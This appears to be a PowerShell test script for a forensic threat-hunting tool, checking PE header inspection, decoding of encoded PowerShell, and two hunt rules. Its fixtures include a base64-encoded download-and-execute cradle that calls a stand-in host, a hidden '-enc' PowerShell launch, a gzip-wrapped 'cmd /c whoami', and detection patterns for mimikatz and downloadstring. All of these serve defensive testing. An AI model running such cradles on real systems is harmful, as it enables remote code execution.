# Test v7.0 expansion: PE header inspection (module 5.7 + hunt rule R80) and
# encoded-PowerShell decode (New-PsDecode + hunt rule R81).
# House harness: extract module Run + functions, stub case CSVs, assert on findings/logs/rows.
$script:src = Get-Content (Join-Path $PSScriptRoot '..\Ophira.ps1') -Raw

$script:passN = 0
$script:failN = 0
function Check { param([string]$Name, [bool]$Cond)
    if ($Cond) { $script:passN++; Write-Host "  PASS  $Name" -ForegroundColor Green }
    else { $script:failN++; Write-Host "  FAIL  $Name" -ForegroundColor Red }
}

function Get-Fn { param([string]$Name)
    $m = [regex]::Match($script:src, "(?s)function $Name \{.*?\r?\n\}")
    if (-not $m.Success) { throw "function $Name not found" }
    return $m.Value
}

# ---- stubs + harness ----
$script:caseCsv = @{}
$script:saved = @{}
$script:logs = New-Object System.Collections.Generic.List[string]
function Import-CaseCsv { param([string]$Name) if ($script:caseCsv.ContainsKey($Name)) { return $script:caseCsv[$Name] } return @() }
function Save-Rows { param([string]$Name, $Rows) $script:saved[$Name] = @($Rows) }
function Write-CaseLog { param([string]$m) $script:logs.Add($m) }
function Get-KnownBadRegexes { return @('(?i)mimikatz') }
function Test-IsUserWritablePath { param([string]$Path) return $false }
function Get-SignatureInfo { param([string]$Path)
    if (-not $Path -or -not (Test-Path -LiteralPath $Path)) { return $null }
    try {
        $sig = Get-AuthenticodeSignature -LiteralPath $Path
        $signer = ''
        if ($sig.SignerCertificate) { $signer = ($sig.SignerCertificate.Subject -replace ',.*$', '') -replace '^CN=', '' }
        return [pscustomobject]@{ Status = "$($sig.Status)"; Signer = $signer }
    } catch { return $null }
}
$script:Verbosity = 2

Invoke-Expression (Get-Fn 'Get-Sha256Hex')
Invoke-Expression (Get-Fn 'Get-InvariantDate')
Invoke-Expression (Get-Fn 'New-HuntFindings')

function Invoke-Hunt {
    New-HuntFindings | Out-Null
    return @($script:saved['hunt_findings'])
}

function Reset-Fixtures {
    foreach ($k in @('pe_inspect', 'ps_decoded', 'amcache', 'processes', 'services', 'powershell_events', 'sysmon_registry',
        'security_proc_events', 'sysmon_proc_create', 'dns_cache', 'system_new_services', 'security_auth_events',
        'sysmon_network', 'security_kerberos', 'adidns_records', 'motw_shortcuts')) { $script:caseCsv[$k] = @() }
}

Write-Host '--- v7.0 expansion: PE inspect + PS decode (test_v406) ---'

$tmp = Join-Path $env:TEMP "ophira_v406_$PID"
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
$notepad = Join-Path $env:windir 'System32\notepad.exe'
$fakeExe = Join-Path $tmp 'totally_legit.exe'
Set-Content -LiteralPath $fakeExe -Value 'not a portable executable at all' -Encoding Ascii

# ================= module 5.7: PE header inspection =================
$m57 = [regex]::Match($script:src, "(?s)Id = '5\.7';.*?Run = \{(.*?)\r?\n        \} \}")
Check 'M-1 module 5.7 PE inspect exists' $m57.Success
Check 'M-2 module saves pe_inspect' ($m57.Success -and $m57.Value -match [regex]::Escape("Save-Rows -Name 'pe_inspect'"))
Check 'M-3 module computes exec-section entropy' ($m57.Success -and $m57.Value -match 'entropy' -and $m57.Value -match '0x20000000')
Check 'M-4 module checks certificate dir + Authenticode' ($m57.Success -and $m57.Value -match 'Get-SignatureInfo')
if ($m57.Success) {
    $script:saved = @{}
    $script:logs.Clear()
    $script:caseCsv['amcache'] = @(
        [pscustomobject]@{ Path = $notepad },
        [pscustomobject]@{ Path = $fakeExe },
        [pscustomobject]@{ Path = 'C:\Users\jsmith\gone.exe' }
    )
    $script:caseCsv['processes'] = @()
    $script:caseCsv['services'] = @()
    $ok = $true
    try { & ([ScriptBlock]::Create($m57.Groups[1].Value)) } catch { $ok = $false; Write-Host "  module threw: $($_.Exception.Message)" -ForegroundColor Red }
    Check 'M-5 module Run does not throw' $ok
    $rows = @($script:saved['pe_inspect'])
    Check 'M-6 missing candidate skipped (2 rows from 3 candidates)' ($rows.Count -eq 2)
    $np = @($rows | Where-Object { "$($_.Path)" -eq $notepad })[0]
    Check 'M-7 signed binary parsed (compile time + sections)' ($null -ne $np -and "$($np.CompileTime)" -match '^\d{4}-\d{2}-\d{2}' -and [int]$np.Sections -ge 2)
    Check 'M-8 exec entropy numeric in 0..8' ($null -ne $np -and $np.ExecEntropy -ge 0 -and $np.ExecEntropy -le 8)
    Check 'M-9 signing status carried' ($null -ne $np -and "$($np.SignStatus)" -match '\w')
    Check 'M-10 not-a-PE flagged honestly' (@($rows | Where-Object { "$($_.Notes)" -match 'not a PE' }).Count -eq 1)
    Check 'M-11 row count logged' (@($script:logs | Where-Object { $_ -match 'pe_inspect' }).Count -ge 1)
    # empty case -> honest log, no rows
    $script:saved = @{}
    $script:logs.Clear()
    $script:caseCsv['amcache'] = @()
    $ok = $true
    try { & ([ScriptBlock]::Create($m57.Groups[1].Value)) } catch { $ok = $false }
    Check 'M-12 empty candidates -> no rows, no throw, honest log' ($ok -and @($script:saved['pe_inspect']).Count -eq 0 -and (@($script:logs | Where-Object { $_ -match 'no (PE|binary) candidates' }).Count -ge 1))
} else {
    foreach ($n in 5..12) { Check "M-$n (skipped, module missing)" $false }
}

# ================= New-PsDecode =================
Add-Type -AssemblyName System.IO.Compression -ErrorAction SilentlyContinue
$encB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("iex (New-Object Net.WebClient).DownloadString('http://x.example/a.ps1')"))
$ms = New-Object IO.MemoryStream
$gz = New-Object IO.Compression.GZipStream($ms, [IO.Compression.CompressionMode]::Compress)
$sw = New-Object IO.StreamWriter($gz)
$sw.Write('start-process cmd -ArgumentList /c whoami')
$sw.Close()
$gzipB64 = [Convert]::ToBase64String($ms.ToArray())
$longB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(('A' * 4000)))

try { Invoke-Expression (Get-Fn 'New-PsDecode'); Check 'D-1 New-PsDecode exists' $true } catch { Check 'D-1 New-PsDecode exists' $false; Write-Host "  $_" -ForegroundColor Red }

$script:saved = @{}
$script:logs.Clear()
$script:caseCsv['powershell_events'] = @(
    [pscustomobject]@{ TimeCreated = '2026-11-29 10:00:00'; Id = '4104'; Provider = 'PWSH'; Level = 'Information'; Message = "Creating Scriptblock Text (1 of 1): powershell -nop -w hidden -enc $encB64" },
    [pscustomobject]@{ TimeCreated = '2026-11-29 10:05:00'; Id = '4104'; Provider = 'PWSH'; Level = 'Information'; Message = "Creating Scriptblock Text (1 of 1): [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('$gzipB64')) | iex" },
    [pscustomobject]@{ TimeCreated = '2026-11-29 10:06:00'; Id = '4104'; Provider = 'PWSH'; Level = 'Information'; Message = 'Creating Scriptblock Text (1 of 1): Get-Process | Out-File log.txt' },
    [pscustomobject]@{ TimeCreated = '2026-11-29 10:07:00'; Id = '4103'; Provider = 'PWSH'; Level = 'Information'; Message = "module load -enc $encB64" },
    [pscustomobject]@{ TimeCreated = '2026-11-29 10:08:00'; Id = '4104'; Provider = 'PWSH'; Level = 'Information'; Message = "Creating Scriptblock Text (1 of 1): powershell -enc $longB64" }
)
$ok = $true
try { New-PsDecode } catch { $ok = $false; Write-Host "  decode threw: $($_.Exception.Message)" -ForegroundColor Red }
$dec = @($script:saved['ps_decoded'])
Check 'D-2 decode runs clean' $ok
Check 'D-3 only encoded 4104 rows decoded (3 of 5 events)' ($dec.Count -eq 3)
$r1 = @($dec | Where-Object { "$($_.Decoded)" -match 'DownloadString' })[0]
Check 'D-4 -enc payload decoded (UTF-16LE)' ($null -ne $r1)
Check 'D-5 enc-cmd marker recorded' ($null -ne $r1 -and "$($r1.Marker)" -eq 'enc-cmd')
Check 'D-6 payload markers extracted' ($null -ne $r1 -and "$($r1.PayloadMarkers)" -match 'downloadstring' -and "$($r1.PayloadMarkers)" -match '(?i)iex|invoke-expression')
$r2 = @($dec | Where-Object { "$($_.Decoded)" -match 'whoami' })[0]
Check 'D-7 gzip base64-literal decoded' ($null -ne $r2 -and "$($r2.Marker)" -match 'gzip' -and "$($r2.Marker)" -match 'base64-literal')
$rl = @($dec | Where-Object { "$($_.Chars)" -eq $longB64.Length })[0]
Check 'D-8 long payload truncated with marker' ($null -ne $rl -and "$($rl.Decoded)" -like '*[truncated]*')
Check 'D-9 rows saved as ps_decoded' ($script:saved.ContainsKey('ps_decoded'))
$script:saved = @{}
$script:caseCsv['powershell_events'] = @()
try { New-PsDecode } catch { }
Check 'D-10 no events -> no rows, no throw' (@($script:saved['ps_decoded']).Count -eq 0)

# ================= hunt rules R80 (pe_inspect) + R81 (ps_decoded) =================
Reset-Fixtures
$script:caseCsv['pe_inspect'] = @(
    [pscustomobject]@{ Path = 'C:\Users\jsmith\AppData\Local\evil.exe'; SizeMB = '0.4'; CompileTime = '2026-11-29'; CompileNote = 'future compile time'; Sections = '5'; NonStd = '. packed'; ExecEntropy = '7.41'; CertDir = 'No'; SignStatus = 'NotSigned'; Signer = ''; PackedUnsigned = 'True'; Notes = '' },
    [pscustomobject]@{ Path = 'C:\Windows\System32\notepad.exe'; SizeMB = '0.3'; CompileTime = '2024-01-01'; CompileNote = ''; Sections = '5'; NonStd = ''; ExecEntropy = '6.21'; CertDir = 'Yes'; SignStatus = 'Valid'; Signer = 'Microsoft'; PackedUnsigned = 'False'; Notes = '' }
)
$script:caseCsv['ps_decoded'] = @(
    [pscustomobject]@{ Time = '2026-11-29 10:00:00'; Marker = 'enc-cmd'; Chars = '512'; PayloadMarkers = 'invoke-expression; downloadstring; webclient'; Decoded = 'iex (New-Object Net.WebClient).DownloadString(http://x.example/a.ps1)' },
    [pscustomobject]@{ Time = '2026-11-29 10:05:00'; Marker = 'gzip base64-literal'; Chars = '256'; PayloadMarkers = 'start-process'; Decoded = 'start-process cmd' }
)
$f = Invoke-Hunt
$r80 = @($f | Where-Object { "$($_.Rule)" -eq 'Unsigned binary with packing indicators' })
Check 'R80-1 packed-unsigned finding fires (medium)' ($r80.Count -eq 1 -and "$($r80[0].Severity)" -eq 'medium')
Check 'R80-2 attack T1027.002 + entity path' ("$($r80[0].Attck)" -eq 'T1027.002' -and "$($r80[0].Entity)" -match 'evil\.exe')
Check 'R80-3 evidence carries entropy + compile note' ("$($r80[0].Evidence)" -match '7\.41' -and "$($r80[0].Evidence)" -match 'future compile time')
Check 'R80-4 signed clean binary silent' (@($f | Where-Object { "$($_.Entity)" -match 'notepad' }).Count -eq 0)
$r81 = @($f | Where-Object { "$($_.Rule)" -eq 'Decoded PowerShell payload downloads and executes' })
Check 'R81-1 download+exec decode fires (medium)' ($r81.Count -eq 1 -and "$($r81[0].Severity)" -eq 'medium')
Check 'R81-2 attack T1059.001 + evidence snippet' ("$($r81[0].Attck)" -eq 'T1059.001' -and "$($r81[0].Evidence)" -match 'DownloadString')
Check 'R81-3 non-download decode report-only (no finding)' (@($f | Where-Object { "$($_.Evidence)" -match 'start-process cmd' }).Count -eq 0)
Check 'R80-5 trace logged' (@($script:logs | Where-Object { $_ -match '^R80 pe inspect' }).Count -ge 1)
Check 'R81-4 trace logged' (@($script:logs | Where-Object { $_ -match '^R81 encoded PS payload decode' }).Count -ge 1)

# ================= wiring pins =================
Check 'P-1 regen step registered' $script:src.Contains("& `$rgStep 'ps payload decode' 'New-PsDecode' { New-PsDecode }")
Check 'P-2 desc entry pe_inspect' ($script:src -match "pe_inspect.*=.*PE header audit")
Check 'P-3 desc entry ps_decoded' ($script:src -match "ps_decoded.*=.*encoded PowerShell")
Check 'P-4 coverage entries (weight 2 both)' (@([regex]::Matches($script:src, "Add-Cov '[^']*(PE header|Encoded PowerShell)[^']*'")).Count -eq 2)
Check 'P-5 report loads pe_inspect + ps_decoded' ($script:src -match '\$peR = @\(Import-CaseCsv ''pe_inspect''\)' -and $script:src -match '\$psDecR = @\(Import-CaseCsv ''ps_decoded''\)')
Check 'P-6 report sections present' ($script:src -match 'Binary inspection \(PE headers' -and $script:src -match 'Decoded PowerShell payloads')
Check 'P-7 snapshot nav counts extended' ($script:src -match '\$peR\.Count \+ \$psDecR\.Count')
Check 'P-8 tactic map has T1027.002 + T1059.001' ($script:src -match "'T1027\.002'\s*=" -and $script:src -match "'T1059\.001'\s*=")
Check 'P-9 decoded payloads render via clip cell' ([regex]::Matches($script:src, "(?s)Decoded PowerShell payloads.*?New-ClipCell").Count -ge 1)

Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
Write-Host ''
Write-Host "RESULT: $script:passN passed, $script:failN failed"
if ($script:failN -gt 0) { exit 1 }
